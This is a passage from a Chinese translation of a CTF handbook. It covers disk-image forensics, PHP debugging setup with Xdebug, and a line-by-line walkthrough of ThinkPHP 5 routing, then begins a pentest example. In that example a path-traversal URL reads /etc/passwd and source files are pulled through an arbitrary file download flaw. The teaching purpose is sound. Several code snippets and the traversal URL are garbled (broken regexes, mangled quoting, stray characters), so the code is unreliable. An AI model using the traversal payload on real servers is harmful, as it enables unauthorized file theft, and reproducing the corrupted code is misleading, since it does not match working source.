CTF 中的磁盘取证挑战通常提供一个未知格式的磁盘镜像，要求参赛者分析用户留下的使用痕迹以找到隐藏数据。因为磁盘取证是基于文件的分析，它经常与其他考察取证方向的检查相结合，更接近真实的取证工作。磁盘取证通常比内存取证包含更多信息，但由于信息量更大，相对更容易定位用户的具体使用痕迹。磁盘取证通常不需要特殊软件，除非是特殊格式的磁盘镜像，例如 VMWare 的`VMDK`或 Encase 的`EWF`。

#### 9.4.3.2 磁盘镜像取证常见操作

与内存取证类似，磁盘取证的第一步是确定磁盘类型并挂载磁盘，这可以使用 UNIX/Linux 自带的`file`命令完成，如图 9.30 所示。![](img/506531_1_En_9_Fig30_HTML.png)

图 9.30

确定磁盘类型

确认类型后，可以使用`fdisk –l`命令查看磁盘上的卷信息，获取卷类型、偏移量等。如图 9.31 所示。然后可以使用`mount`命令挂载磁盘镜像。命令格式如下。

```
mount -o <option> -t <File system type> <Image path> <Mount point path>
```

![](img/506531_1_En_9_Fig31_HTML.png)

图 9.31



获取卷类型、偏移量等。

对于本地文件系统挂载，通常会包含“loop”选项；如果是上述的多分区镜像，则应添加“offset”选项并指定其值。如果文件系统不是系统原生支持的，则需要安装相关驱动程序，例如在 Linux 下挂载 NTFS 文件系统需要安装 NTFS-3g 驱动。成功挂载后的文件夹如图 9.32 所示。

![](img/506531_1_En_9_Fig32_HTML.png)

图 9.32

成功挂载后的文件夹

一旦挂载成功，挑战制作者在制作镜像时必然操作过该文件系统，因此可以在常规取证步骤中分析文件系统的使用痕迹。例如，在 Linux 文件系统的“.bash_history”文件和 Windows 的“最近使用”文件夹中，都存在文件系统操作的历史记录，参见图 9.33。

![](img/506531_1_En_9_Fig33_HTML.png)

图 9.33

获取文件系统操作历史记录

一旦获得可疑文件，就可以提取出来进行二进制分析。在大多数情况下，可疑文件本身会使用其他信息隐藏技术，例如隐写术。

一些磁盘镜像取证类挑战侧重于某些文件系统的独特特征，例如 EXT 系列文件系统中的 inode 恢复、FAT 系列文件系统中的 FAT 表恢复、APFS 文件系统的快照特性以及纳秒时间戳特性等。当在文件分析中遇到瓶颈时，不妨了解一下文件系统本身的特性，以寻找突破口。

### 9.4.3.3 磁盘镜像取证总结

磁盘取证挑战与内存取证挑战类似，通常与压缩包分析、图像隐写等其他类型的挑战相结合。只要参与者熟悉常见镜像，能够确定镜像类型并挂载或提取文件，并对文件系统有一定的了解，就能成功解决磁盘取证相关的挑战。

## 9.5 总结

随着 CTF 竞赛的不断发展，Misc 类挑战考察的知识点范围更广，比几年前简单的图片隐写难度更大。由于篇幅限制，本章仅简要介绍了 CTF 中出现频率较高的几种杂项挑战。正如本章引言所述，在高质量的比赛中，除了本章描述的常规挑战类型外，参与者还会遇到许多新颖的挑战，这些挑战要么考验他们知识的深度和广度，要么考验他们快速学习的能力。解决这些挑战需要一定的计算机专业知识、搜索引擎使用能力、阅读大量资料以及快速学习能力。

© 作者，经 Springer Nature Singapore Pte Ltd.独家许可，2022 年。Nu1L 团队《CTFer 手册》[`doi.org/10.1007/978-981-19-0336-6_10`](https://doi.org/10.1007/978-981-19-0336-6_10)

# 10. 代码审计

Nu1L 团队^(1  )(1)Nu1L 团队，中国上海

在 CTF 竞赛中，经常会出现各种代码审计挑战，可以说 CTF 挑战中的代码审计流程与现实非常接近。代码审计的本质是发现代码中的缺陷，本章仅以主流的 PHP 和 Java 语言代码审计为例，使读者不仅了解 CTF 代码审计挑战，还能积累一些实际的代码审计经验。

## 10.1 PHP 代码审计

### 10.1.1 环境搭建

俗话说，“工欲善其事，必先利其器”，在正式审计 PHP 代码之前，你需要确保拥有合适的工具和开发环境，这样才能在审计时事半功倍。

PHP 代码审计主要分为两种方法：静态分析和动态分析。

*   静态分析是在不实际执行 PHP 程序的情况下，分析程序以发现其中问题的过程。

*   动态分析是在真实或虚拟处理器上执行 PHP 程序，并通过观察运行时生成的值（如变量内容、函数执行结果等）来达到理清代码流程、分析函数逻辑等目的，从而从中挖掘漏洞。

由于动态调试技术众多，本节以动态调试为例，详细说明如何搭建动态调试环境。

首先，你需要将 PHP 安装到你的计算机上。由于有许多预构建的 PHP 集成环境，例如`xampp`、`phpstudy`、`mamp`等，本部分我们将选择`phpstudy`，你可以根据自己的喜好选择任何 PHP 开发环境。安装 PHP 后，你应该安装`XDebug`，这是用于动态分析的扩展（你可以访问`XDebug`的主页[`​xdebug.​org/​download.​php`](https://xdebug.org/download.php)下载与你环境兼容的版本）。

如果你不知道选择哪个版本的`XDebug`或不知道如何安装，可以使用`https://xdebug.org/wizard.php`提供的工具（参见图 10.1），然后在浏览器中访问本地环境的`phpinfo`页面（参见图 10.2）。点击“Analyse my `phpinfo()` output”按钮。将整个`phpinfo`输出粘贴到图 10.1 的文本框中，然后点击“Analyse my `phpinfo()` output”按钮，即可看到`XDebug`提供的安装指南，参见图 10.3。

![](img/506531_1_En_10_Fig1_HTML.png)

图 10.1

DLL 文件

![](img/506531_1_En_10_Fig2_HTML.png)

图 10.2

`phpinfo`

![](img/506531_1_En_10_Fig3_HTML.png)

图 10.3

`XDebug`提供的安装指南

然后下载图 10.3 中给出的 DLL 文件，将其放置在 PHP 目录的`ext`目录中，并修改`php.ini`文件。打开`php.ini`文件，在文件末尾添加以下几行。

```
[XDebug]
; The directory where the profiler output will be written to, make sure that the user who the PHP will be running as has write permissions to that directory.
xdebug.profiler_output_dir="C:\phpStudy\PHPTutorial\tmp\xdebug"
; directory to store stack trace file (change according to your own environment)
xdebug.trace_output_dir="C:\\phpStudy\PHPTutorialtmp\xdebug"
; path to the xdebug library file (change according to your own environment).
zend_extension = "C:\phpStudy\PHPTutorial\\php-7.1.13-nts\ext\php_xdebug-2.7.2-7.1-vc14-nts.dll"
; enable remote debugging
xdebug.remote_enable = On
; IP Address
xdebug.remote_host="127.0.0.1"
; port that xdebug to listen on and corresponding protocol.
xdebug.remote_port=9000
xdebug.remote_handler=dbgp
; idekey
xdebug.idekey="PHPSTORM"
xdebug.profiler_enable = On
xdebug.auto_trace=On
xdebug.collect_params=On
xdebug.collect_return=On
```

保存文件，重启 Apache，打开`phpinfo`页面，然后搜索关键字“xdebug”。如果能找到图 10.4 所示的内容，则说明你的配置正确。

![](img/506531_1_En_10_Fig4_HTML.png)

图 10.4

`phpinfo`中的关键字“xdebug”



一旦配置好 XDebug，你需要下载一个名为 PhpStorm 的 IDE 来使用它（你可以自行查找安装方法）。安装完成后，启动 PhpStorm，选择“Configure → Settings”（参见图 10.5），然后选择“Languages&Frameworks → PHP → Debug”。“并将调试端口设置为 9000”（参见图 10.6）。

![](img/506531_1_En_10_Fig5_HTML.png)

图 10.5

phpstorm 设置

![](img/506531_1_En_10_Fig6_HTML.png)

图 10.6

设置调试

点击左侧的 Debug 菜单来配置 DGBp 代理，并在“IDE key”中填入与 `php.ini` 中相同的值，即“PHPSTORM”，“Host”填“127.0.0.1”，“Port”填“9000”，参见图 10.7。

![](img/506531_1_En_10_Fig7_HTML.png)

图 10.7

设置调试

准备工作完成后，你就可以开始调试 PHP 程序了。首先，你应该使用 PhpStorm 打开一个本地 PHP 网站。这里以内置的 phpmyadmin 为例，你可以选择“File → Settings → Languages&Frameworks → PHP → Servers”菜单，然后点击“+”按钮添加一个服务器，并根据你的运行时设置填写相应的值，参见图 10.8。

![](img/506531_1_En_10_Fig8_HTML.png)

图 10.8

根据你的运行时设置填写值

你可以通过打开 `index.php` 文件并在该行左侧点击来添加或移除第一行的断点，参见图 10.9。现在点击右上角的“Add configuration”按钮（图 10.10），然后点击“+”按钮并选择“PHP Web Application”或“PHP Web Page”选项，如图 10.11 所示。

![](img/506531_1_En_10_Fig9_HTML.png)

图 10.9

在行左侧点击

![](img/506531_1_En_10_Fig10_HTML.png)

图 10.10

点击“+”按钮

![](img/506531_1_En_10_Fig11_HTML.png)

图 10.11

点击“+”按钮

由于 phpMyAdmin 位于 phpstudy 的子目录中，请将起始地址设置为“/phpmyadmin”，参见图 10.12。

![](img/506531_1_En_10_Fig12_HTML.png)

图 10.12

将起始地址设置为“/phpmyadmin”

点击右上角的 Debug 按钮，参见图 10.13。PhpStorm 将自动启动浏览器并重定向到网页，然后在之前设置的断点处暂停，你可以看到一些调试信息，例如不同变量的值，参见图 10.14。然后你可以通过图 10.15 所示的按钮进行调试。

![](img/506531_1_En_10_Fig13_HTML.png)

图 10.13

点击右上角的 Debug 按钮

![](img/506531_1_En_10_Fig14_HTML.png)

图 10.14

结果

![](img/506531_1_En_10_Fig15_HTML.png)

图 10.15

通过按钮进行调试

但是，在浏览网页的同时进行调试仍然不够方便。为了解决这个问题，推荐使用一个名为 Xdebug Helper 的扩展。

首先，在 Firefox 的扩展中心搜索“Xdebug Helper”，找到并添加它，参见图 10.16。更改 Xdebug Helper 中的配置，将“IDE key”的值设置为“PHPSTORM”，参见图 10.17。

![](img/506531_1_En_10_Fig16_HTML.png)

图 10.16

在 Firefox 的扩展中心搜索“Xdebug Helper”

![](img/506531_1_En_10_Fig17_HTML.png)

图 10.17

更改 Xdebug Helper 中的配置，将“IDE key”的值设置为“PHPSTORM”

点击保存按钮，返回到网址 `http://127.0.0.1/phpmyadmin`，输入用户名和密码，并将 Xdebug Helper 设置为 Debug 模式，参见图 10.18。然后返回到 PhpStorm 并点击右上角的电话图标以启用远程调试，参见图 10.19。

![](img/506531_1_En_10_Fig18_HTML.png)

图 10.18

将 Xdebug Helper 设置为 Debug 模式

![](img/506531_1_En_10_Fig19_HTML.png)

图 10.19

点击右上角的电话图标以启用远程调试

回到你的 Firefox 浏览器，点击“Login”按钮，它将自动跳转回 phpstorm 中的断点，并显示你输入的用户名和密码，参见图 10.20。

![](img/506531_1_En_10_Fig20_HTML.png)

图 10.20

显示你输入的用户名和密码

至此，动态调试环境已经搭建并运行起来了。

### 10.1.2 如何进行审计

在开始代码审计时，许多人常常对如何审计源代码、从哪里开始以及如何有效快速地找到漏洞感到困惑。框架中使用的代码相当晦涩难懂，那么如何快速有效地分析框架路由呢？以下是在 ThinkPHP 5.0.24 中快速分析框架路由的一个示例。

从 ThinkPHP 网站 (`http://www.thinkphp.cn/down/1279.html`) 下载 ThinkPHP 5.0.24 核心版本的源代码。源代码结构如图 10.21 所示。其中，`vendor` 是放置第三方依赖的目录，`thinkphp` 是放置框架核心组件的目录，`runtime` 是运行时日志目录，`public` 是网页中使用的资源（如图片）的目录，`extend` 是扩展库目录，`application` 目录用于网站功能。

![](img/506531_1_En_10_Fig21_HTML.png)

图 10.21

源代码结构 (thinkphp)

开始审计时，你需要找到整个框架的入口点。通常，程序的入口点可以在 `index.php` 中找到，因此在分析源代码时，你可以从 `index.php` 开始。ThinkPHP 的 `index.php` 位于 `public` 文件夹中，因此用 PhpStorm 打开 `thinkphp_5.0.24` 文件夹，然后打开 `public` 目录，找到 `index.php` 并打开它，内容如下。

```php
<?php
// Define the application directory
define('APP_PATH', __DIR__ . '/../application/');
// Load the framework bootloader file.
require __DIR__ . '/../thinkphp/start.php';
```

入口点的代码很简单，并且有良好的注释。它包含了 `start.php`，因此下一步是追踪 `start.php` 的内容（在 PHP 审计中，如果一个文件被包含，通常需要追踪它）。

在 PhpStorm 中，你可以通过右键点击被包含的文件并在弹出菜单中选择“Go To → Decralation”（参见图 10.22）来自动打开被包含的文件，或者使用图 10.22 中的相应快捷键。读者也可以使用图 10.22 中显示的相应快捷键。同样的快捷键也可以用来追踪到任何函数，这非常方便。

![](img/506531_1_En_10_Fig22_HTML.png)

图 10.22

使用相应的快捷键

`start.php` 中的代码如下。




##### ThinkPHP 引导文件

```php
<?php
namespace think;

// ThinkPHP 引导文件

// 1. 加载基础文件
require __DIR__ . '/base.php';

// 2. 执行应用
App::run()->send();
```

这里的代码包含了 `base.php` 文件，该文件也需要追踪。其核心内容如下。

```php
<?php
// 一些常量定义操作

// 加载 .env 中的环境变量

// 注册自动类加载器
\think\Loader::register();

// 注册异常处理机制。
\think\Error::register();

// 加载约定配置文件。
\think\Config::set(include THINK_PATH.'convention'.EXT);
```

这里需要理解 `\Think\Loader::register()` 函数的功能，并进行追踪。

```php
public static function register($autoload = null) {
    // 注册系统自动加载器
    spl_autoload_register($autoload ?: 'think\\Loader::autoload', true, true);

    // 添加对 composer 自动加载机制的支持
    if (is_dir(VENDOR_PATH.'composer')) {
        if (PHP_VERSION_ID >= 50600 && is_file(VENDOR_PATH.'composer'.DS.'autoload_static.php')) {
            require VENDOR_PATH.'composer'.DS.'autoload_static.php';
            $declaredClass = get_declared_classes();
            $composerClass = array_pop($declaredClass);
            foreach(['prefixLengthsPsr4', 'prefixDirsPsr4', 'fallbackDirsPsr4',
                'prefixesPsr0', 'fallbackDirsPsr0', 'classMap', 'files'] as $attr) {
                if (property_exists($composerClass, $attr)) {
                    self::${$attr} = $composerClass::${$attr};
                }
            }
        } else {
            self::registerComposerLoader();
        }
    }

    // 添加命名空间定义
    self::addNamespace([
        'think' => LIB_PATH.'think'.DS,
        'behavioror' => LIB_PATH.'behavioror'.DS,
        'traits' => LIB_PATH.'traits'.DS,
    ]);

    // 加载类映射文件。
    if (is_file(RUNTIME_PATH.'classmap'.EXT)) {
        self::addClassMap(__include_file(RUNTIME_PATH.'classmap'.EXT));
    }

    self::loadComposerAutoloadFiles();

    // 自动加载扩展目录的代码。
    self::$fallbackDirsPsr4[] = rtrim(EXTEND_PATH, DS);
}
```

该函数的主要功能是注册自动加载函数，并自动注册 composer 和命名空间以供后续使用。

`App::run()->send()` 在 `start.php` 末尾被调用。其中，`run()` 是代码审计期间框架的核心函数。由于该函数实现较为复杂，我们将介绍其内部的核心组件。简化后的代码如下。

```php
public static function run(Request $request = null) {
    $request = is_null($request) ? Request::instance() : $request;

    try {
        $config = self::initCommon();
        /** initCommon 是初始化基本配置的函数。它在内部调用 self::init() 来初始化数据库信息、扩展以及其他配置信息。这些值存储在 $config 变量中。
        省略的部分包括模块绑定、默认过滤器和语言设置，这些在代码审计中用处不大。 **/

        // 监听应用调度
        Hook::listen('app_dispatch', self::$dispatch);

        // 获取应用调度信息。
        $dispatch = self::$dispatch;

        // 当调度信息未设置时，进行 URL 路由检测
        if (empty($dispatch)) {
            $dispatch = self::routeCheck($request, $config);
        }

        // 保存当前调度信息。
        $request->dispatch($dispatch);

        /** 省略了调试日志和缓存检查部分 **/
        $data = self::exec($dispatch, $config);

        /** 省略了过滤响应内容的过程 **/
        return $response;
```

`run()` 函数首先调用 `initCommon()`，通过调用 `self::init()` 来初始化配置，这一点非常重要。在 `init()` 函数中，它读取数据库配置文件、行为扩展等。

下一个关键函数 `self::routeCheck()` 用于路由调度，其代码如下。

```php
public static function routeCheck($request, array $config) {
    $path = $request->path();
    $depr = $config['pathinfo_depr'];
    $result = false;

    // 路由检查
    $check = !is_null(self::$routeCheck) ? self::$routeCheck : $config['url_route_on'];
    if ($check) {
        /** 跳过静态路由读取和判断 **/
    }

    // 如果路由无效，ThinkPHP 将使用 模块/控制器/操作/参数 的方式自动搜索控制器
    if (false === $result) {
        $result = Route::parseUrl($path, $depr, $config['controller_auto_search']);
    }

    return $result;
```

毫不意外，`self::routeCheck` 函数以调用 `$request->path()` 开始，如下所示。

```php
public function path() {
    if (is_null($this->path)) {
        $suffix = Config::get('url_html_suffix');
        $pathinfo = $this->pathinfo();
        if (false === $suffix) {
            $this->path = $pathinfo; // 禁用伪静态访问
        } else if ($suffix) {
            // 移除正常的 URL 后缀。
            $this->path = preg_replace('/\. ('.ltrim($suffix, '.') .') $/i', '', $pathinfo);
        } else { // 允许使用任何后缀访问
            $this->path = preg_replace('/\.') . $this->ext().' $/i', '', $pathinfo);
        }
    }
    return $this->path;
}
```

该函数在第一个 `if` 语句中再次调用了 `$this->pathinfo()`。

```php
public function pathinfo() {
    if (is_null($this->pathinfo)) {
        if (isset($_GET[Config::get('var_pathinfo')])) {
            // 判断 URL 中是否有兼容模式参数。
            $_SERVER['PATH_INFO'] = $_GET[Config::get('var_pathinfo')];
            unset($_GET[Config::get('var_pathinfo')]);
        } elseif (IS_CLI) {
            // 检查代码是否在 CLI 模式下调用，例如 php index.php module/controller/action/params/...
            $_SERVER['PATH_INFO'] = isset($_SERVER['argv'][1]) ? $_SERVER['argv'][1] : '';
        }

        // 解析 PATHINFO 信息
        if (!isset($_SERVER['PATH_INFO'])) {
            foreach (Config::get('pathinfo_fetch') as $type) {
                if (!empty($_SERVER[$type])) {
                    $_SERVER['PATH_INFO'] = (0 === strpos($_SERVER[$type], \\\)$_SERVER['SCRIPT_NAME'])) ? substr($_SERVER[$type], \\strlen($_SERVER['SCRIPT_NAME'])) : $_SERVER[$type];
                    break;
                }
            }
        }
        $this->pathinfo = empty($_SERVER['PATH_INFO']) ? '/' : ltrim($_SERVER['PATH_INFO'], '/');
    }
    return $this->pathinfo;
}
```

此函数对应 ThinkPHP 5 中的两种路由调度机制，即兼容模式和 PATHINFO 模式。兼容模式包含在第一个 `if` 分支中。框架可以通过 `$_GET[Config::get('var_pathinfo')]` 中的值将请求调度到相应的控制器。`Config::get('var_pathinfo')` 的值默认为 ‘s’，因此构造的 URL 类似于 `index.php?s=/home/index/index`。而 PATHINFO 模式则是形如 `index.php/home/index/index/index` 的有效 URL。




现在让我们回到 `routeCheck()` 函数。（静态路由处理过程已省略，供读者自行分析。）以下部分主要聚焦于动态路由分发机制的处理分析。关键语句如下：

```php
$result = Route::parseUrl($path, $depr, $config['controller_auto_search']);
```

`parseUrl()` 函数如下所示。

```php
public static function parseUrl($url, $depr = '/', $autoSearch = false) {
    /** 这里的 $url 形如 /home/index/index，后面可能跟有参数值。例如 /home/index/index/id/1
    此处省略了控制器绑定的代码 **/
    $url = str_replace($depr, '|', $url);
    list($path, $var) = self::parseUrlPath($url);
    $route = [null, null, null];
    if (isset($path)) {
        // 解析路径中定义的模块
        $module = Config::get('app_multi_module') ? array_shift($path) : null;
        if ($autoSearch) {
            ... // 代码已省略，因为自动搜索功能默认关闭。
        } else {
            // 解析路径中定义的控制器
            $controller = !empty($path) ? array_shift($path) : null;
        }
        // 解析路径中定义的操作
        $action = !empty($path) ? array_shift($path) : null;
        // 解析路径中定义的附加参数
        self::parseUrlParams(empty($path) ? '' : implode('|', $path));
        // 路由封装
        $route = [$module, $controller, $action];
        /** 静态路由处理机制已省略。如果访问路由已定义，则返回已定义的路由，否则将抛出 404 异常 **/
    }
    return ['type' => 'module', 'module' => $route];
}
```

该函数以 `self::parseUrlPath($url)` 语句开始。对应的函数声明如下。

```php
private static function parseUrlPath($url) {
    // 替换 $url 内的分隔符，以确保路由使用统一的分隔符。
    $url = str_replace('|', '/', $url);
    $url = trim($url, '/');
    $var = [];
    if (false !== strpos($url, '?')) { // [module/controller/operation?]Parameter1=value1&Parameter2=value2...
        $info = parse_url($url);
        $path = explode('/', $info['path']);
        parse_str($info['query'], $var);
    } elseif (strpos($url, '/')) { // [module/controller/operation]
        $path = explode('/', $url);
    } else {
        $path = [$url];
    }
    return [$path, $var];
}
```

其主要功能是将路由（例如 `/home/index/index`）用 `/` 分割成一个数组。然后将结果赋值给 `$path` 变量。至于 `$url` 中的参数，则存储在一个名为 `$var` 的变量中。接下来的操作是连续调用三次 `array_shift`，分别从 `$path` 中弹出模块、控制器和操作。然后调用 `parseUrlParams` 函数来解析附加参数。如果在三次 `array_shift` 操作后 `$path` 数组中还有剩余参数，它将使用 `|` 将剩余参数拼接成一个字符串，并将其作为函数调用的参数。

`parseUrlParams()` 函数的代码如下。

```php
private static function parseUrlParams($url, &$var = []) {
    if ($url) {
        if (Config::get('url_param_type')) {
            $var += explode('|', $url);
        } else {
            preg_replace_callback('/(\w+)\|([^\|]+)/', function ($match) use (&$var) {
                $var[$match[1]] = strip_tags($match[2]);
            }, $url);
        }
    }
    Request::instance()->route($var); // 设置当前请求的参数
}
```

在此函数中，由于 `url_param_type` 默认为 0，按顺序解析参数的功能默认是关闭的，因此它会进入 `else` 分支。`else` 分支按名称解析参数，因此这里使用了正则表达式匹配。如果你传递一个像 `id|1|name|test` 这样的参数，它将解析出 `$var['id']=1` 和 `$var['name']='test'`，并将 `$var` 数组传回 `route()` 函数。为后续操作设置路由参数。

然后它返回到 `parseUrl()` 函数，该函数最终封装路由并返回 `['type' => 'module', 'module' => $route]`。该数组被逐层返回，一路回到 `run()` 函数并赋值给 `$dispatch`，随后被带入 `$data = self::exec($dispatch, $config)` 操作中。



`exec()` 声明如下。

```php
protected static function exec($dispatch, $config) {
    switch ($dispatch['type']) {
        case 'redirect': // redirect
            /** Omitted **/
        case 'module': // module/controller/operation
            $data = self::module($dispatch['module'], $config, isset($dispatch['convert']) ? $dispatch['convert'] : null);
            break;
        case 'controller': // Perform controller actions
            /** Omitted **/
        case 'method': // Callback method
            /** Omitted **/
        case 'function': // Closure
            /** Omitted **/
        case 'response': // Response
            /** Omitted **/
        default:
            throw new \InvalidArgumentException('dispatch type not support');
    }
    return $data;
}
```

`exec()` 函数包含多个分支以处理不同情况。我们将重点关注 `module` 分支，因为我们正在分析动态路由分发过程（这是最常见的分支）。这里的 `$dispatch['module']` 是上面路由解析后返回的 `[$module, $controller, $action]` 数组。使用该值作为参数调用 `self::module()`。其声明如下。

```php
public static function module($result, $config, $convert = null) {
    if (is_string($result)) {
        $result = explode('/', $result);
    }
    $request = Request::instance();
    if ($config['app_multi_module']) { // Multi-Module Deployment
        $module = strip_tags(strtolower($result[0] ?: $config['default_module']));
        $bind = Route::getBind('module');
        $available = false;
        if ($bind) {
            /** the module binding operation is omitted **/
        } elseif (!in_array($module, $config['deny_module_list']) && is_dir(APP_PATH.$module)) {
            $available = true;
        }
        if ($module && $available) { // Module initialization
            // Initialize the module
            $request->module($module);
            $config = self::init($module);
            // Module request cache check
            $request->cache($config['request_cache'], $config['request_cache_expire'], $config['request_cache_except']);
        } else {
            throw new HttpException(404, 'module not exists:'.$module);
        }
    } else { // Single Module Deployment
        $module = '';
        $request->module($module);
    }
    $request->filter($config['default_filter']); // Set the default filtering mechanism
    App::$modulePath = APP_PATH . ($module ? $module . DS : ''); // Current module path
    // Whether or not to automatically convert controllers and operation names
    $convert = is_bool($convert) ? $convert : $config['url_convert'];
    // Get controller name
    $controller = strip_tags($result[1] ? : $config['default_controller']);
    if (!preg_match('/^A-Za-z *$/', $controller)) {
        throw new HttpException(404, 'controller not exists:'.$controller);
    }
    $controller = $convert ? strtolower($controller) : $controller;
    // Get operation name
    $actionName = strip_tags($result[2] ?: $config['default_action']);
    if (!empty($config['action_convert'])) {
        $actionName = Loader::parseName($actionName, 1);
    } else {
        $actionName = $convert ? strtolower($actionName) : $actionName;
    }
    // Set the controller and action of the current request.
    $request->controller(Loader::parseName($controller, 1))->action($actionName);
    // Listen to module_init
    Hook::listen('module_init', $request);
    try {
        $instance = Loader::controller($controller, $config['url_controller_layer'], $config['controller_suffix'], $config['empty_controller']);
    } catch (ClassNotFoundException $e) {
        throw new HttpException(404, 'controller not exists:'.$e->getClass());
    }
    // Get the current operation name
    $action = $actionName.$config['action_suffix'];
    $vars = [];
    if (is_callable([$instance, $action])) {
        // Execute the operation
        $call = [$instance, $action];
        // Strictly get the name of the current method
        $reflect = new \ReflectionMethod($instance, $action);
        $methodName = $reflect->getName();
        $suffix = $config['action_suffix'];
        $actionName = $suffix ? substr($methodName, 0, -strlen($suffix)) : $methodName;
        $request->action($actionName);
    } elseif (is_callable([$instance, '_empty'])) { // null operation
        $call = [$instance, '_empty'];
        $vars = [$actionName];
    } else { // Operation does not exist
        throw new HttpException(404, 'method not exists:'.get_class($instance).'->'.$action.'()');
    }
    Hook::listen('action_begin', $call);
    return self::invokeMethod($call, $vars);
}
```

函数代码较长，其关键点如下。

*   ① 程序取出模块，判断模块是否被禁用以及应用/模块目录是否存在，如果存在，则将 `$available` 设置为 `true`。当 `$module` 和 `$available` 均为 `true` 时，开始执行模块初始化操作。

*   ② 从 `$result` 中取出控制器和操作，并对相应的命名规范进行正则表达式匹配，随后通过以下代码实例化控制器。

```php
$instance = Loader::controller($controller, $config['url_controller_layer'], $config['controller_suffix'], $config['empty_controller']);
```

`controller()` 函数在命名空间中查找控制器类，通过反射返回一个实例，并将其赋值给 `$instance`。

*   ③ 获取实例类后，调用 `is_callable()` 函数判断该操作是否可在控制器中访问（公共方法可被调用，但私有和受保护的方法不能）。如果可以访问，则继续通过反射获取相应的方法名并设置以供后续调用。整个调用链为：`module` → `controller` → `action`。

*   ④ 通过反射获取方法名后，执行 `self::invokeMethod($call, $vars)` 操作。该函数定义如下。



public static function invokeMethod($method, $vars = []) {
    if (is_array($method)) {
        $class = is_object($method[0]) ? $method[0] : self::invokeClass($method[0]);
        $reflect = new \ReflectionMethod($class, $method[1]);
    } else { // Static methods
        $reflect = new \ReflectionMethod($method);
    }
    $args = self::bindParams($reflect, $vars);
    self::$debug && Log::record('[RUN]'.$reflect->class.'->'.$reflect->name.'['.\$reflect->getFileName().']' , 'info');
    return $reflect->invokeArgs(isset($class) ? $class : null, $args);
}

毫不意外，`invokeMethod` 函数首先通过反射获取要执行的方法，然后调用 `bindParams()` 来绑定参数，其定义如下。

```php
private static function bindParams($reflect, $vars = []) {
    // Automatic fetching of request variables
    if (empty($vars)) {
        $vars = Config::get('url_param_type') ? Request::instance()->route() : Request::instance()->param();
    }
    $args = [];
    if ($reflect->getNumberOfParameters() > 0) {
        // Bind parameters sequentially.
        reset($vars);
        $type = key($vars) === 0 ? 1 : 0;
        foreach ($reflect->getParameters() as $param) {
            $args[] = self::getParamValue($param, $vars, $type);
        }
    }
    return $args;
}
```

`bindParams` 函数默认调用 `Request::instance()->param()` 来获取参数值，其定义如下。

```php
public function param($name = '', $default = null, $filter = '') {
    if (empty($this->mergeParam)) {
        $method = $this->method(true);
        switch ($method) {
            // Get request variables automatically.
            case 'POST':
                $vars = $this->post(false);
                break;
            case 'PUT':
            case 'DELETE':
            case 'PATCH':
                $vars = $this->put(false);
                break;
            default:
                $vars = [];
        }
        // Merge current request parameters with parameters from URL address.
        $this->param = array_merge($this->param, $this->get(false), $vars, $this->route(false));
        $this->mergeParam = true;
    }
    if (true === $name) {
        // Get the array containing the information about file uploaded.
        $file = $this->file();
        $data = is_array($file) ? array_merge($this->param, $file) : $this->param;
        return $this->input($data, '', $default, $filter);
    }
    return $this->input($this->param, $name, $default, $filter);
}
```

`param` 函数用于获取请求参数，然后与上述路由参数合并，生成最终的参数数组。获得最终参数数组后，它会调用 `$reflect->getNumberOfParameters()` 来判断被调用的方法是否有参数，如果有，则遍历方法参数数组并执行 `self::getParamValue($param, $vars, $type)`。

```php
private static function getParamValue($param, &$vars, $type) {
    $name = $param->getName();
    $class = $param->getClass();
    if ($class) {
        /** branches where parameters are objects is omitted **/
    } elseif (1 == $type && !empty($vars)) {
        $result = array_shift($vars);
    } elseif (0 == $type && isset($vars[$name])) {
        $result = $vars[$name]; // the most common used branch
    } elseif ($param->isDefaultValueAvailable()) {
        $result = $param->getDefaultValue();
    } else {
        throw new \InvalidArgumentException('method param miss:'.$name);
    }
    return $result;
}
```

默认情况下，`getParamValue` 函数获取被调用方法中所有形参的名称作为键，然后从请求参数数组中取出对应键的值作为实参，从而完成被调用方法参数值的传递。最后，通过调用 `$reflect->invokeArgs(isset($class) ? $class : null, $args)` 来完成请求处理。

至此，ThinkPHP 5 框架中使用的路由分发机制已大致介绍完毕。分析路由分发机制的目标是，当竞争者拿到一份源代码时，他们知道如何入手以及如何通过入口文件运行程序。而不是知道漏洞在哪里，却不知道如何构造 URL 来触发漏洞。但由于篇幅限制，ThinkPHP 5 框架的许多功能并未涉及，例如参数值如何过滤、行为扩展如何工作，以及请求发出后模板如何渲染和响应。如果你对此感兴趣，可以自行查阅代码。

### 10.1.3 示例

1.  从任意文件下载到远程代码执行

在一次授权的渗透测试中，我首先通过了黑盒测试，并在数据下载中发现了以下 URL。

*   `http://xxxxxx.com/download/file?name=test.docx&path=upload/doc/test.docx`

根据经验，这里可能存在任意文件下载漏洞。测试发现通过以下方式。

*   `http://xxxxxx.com/download/file?name=test.docx&path=.../.../.../.../.../etc/passwd /etc/passwd`

可以下载 `passwd` 文件，见图 10.23。因此，得出结论存在任意文件下载漏洞。

![](img/506531_1_En_10_Fig23_HTML.png)

图 10.23 下载任意文件

服务器的响应头中有 “X-Powered-By: PHP/7.0.21”，因此推断这是一个 PHP 网站。思路是下载 `index.php`，然后根据 php 文件中现有的 `require` 或 `include` 语句读取其他文件，以获取尽可能多的源代码，然后进行代码审计以发现更关键的漏洞。`index.php` 的代码如图 10.24 所示。该网站是使用 ThinkPhp 构建的，版本在 `/thinkphp/base.php` 中（见图 10.25），得出的版本号是 5.0.13。

![](img/506531_1_En_10_Fig24_HTML.png)

图 10.24 `index.php` 的代码

![](img/506531_1_En_10_Fig25_HTML.png)

图 10.25 thinkphp 版本

获得版本号后，可以发现其版本受到 2019 年左右出现的 ThinkPHP 5 RCE 漏洞的影响，但 payload 无法直接使用。通过阅读相应的漏洞文件，我们发现存在补丁代码，因此需要寻找网站业务代码中的漏洞。由于应用目录中的模块和控制器是动态加载和调用的，因此无法获得模块文件夹和控制器的确切名称。在 `index.php` 中，可以看到配置文件目录设置为 `config`，因此构造路径 `./config/config.php` 以从配置文件中获取源代码和一些附加信息，见图 10.26。

![](img/506531_1_En_10_Fig26_HTML.png)

图 10.26 从配置文件中获取的源代码和一些附加信息

这暴露了模块名称和控制器名称，因此我们可以构造路径 `./application/admin/controller/Base.php` 来获取源代码，但其中没有可利用的代码。然后，可以使用暴露的模块名称来相应地猜测控制器名称，或者根据常见的控制器名称进行爆破。例如，如果文件下载漏洞的 URL 是 `download/file`，则猜测存在一个名为 `download` 的控制器，因此我们可以构造路径 `./application/admin/controller/download.php` 来下载如图 10.27 所示的源代码。但不幸的是，这只是控制器的唯一操作，没有其他可用的功能。

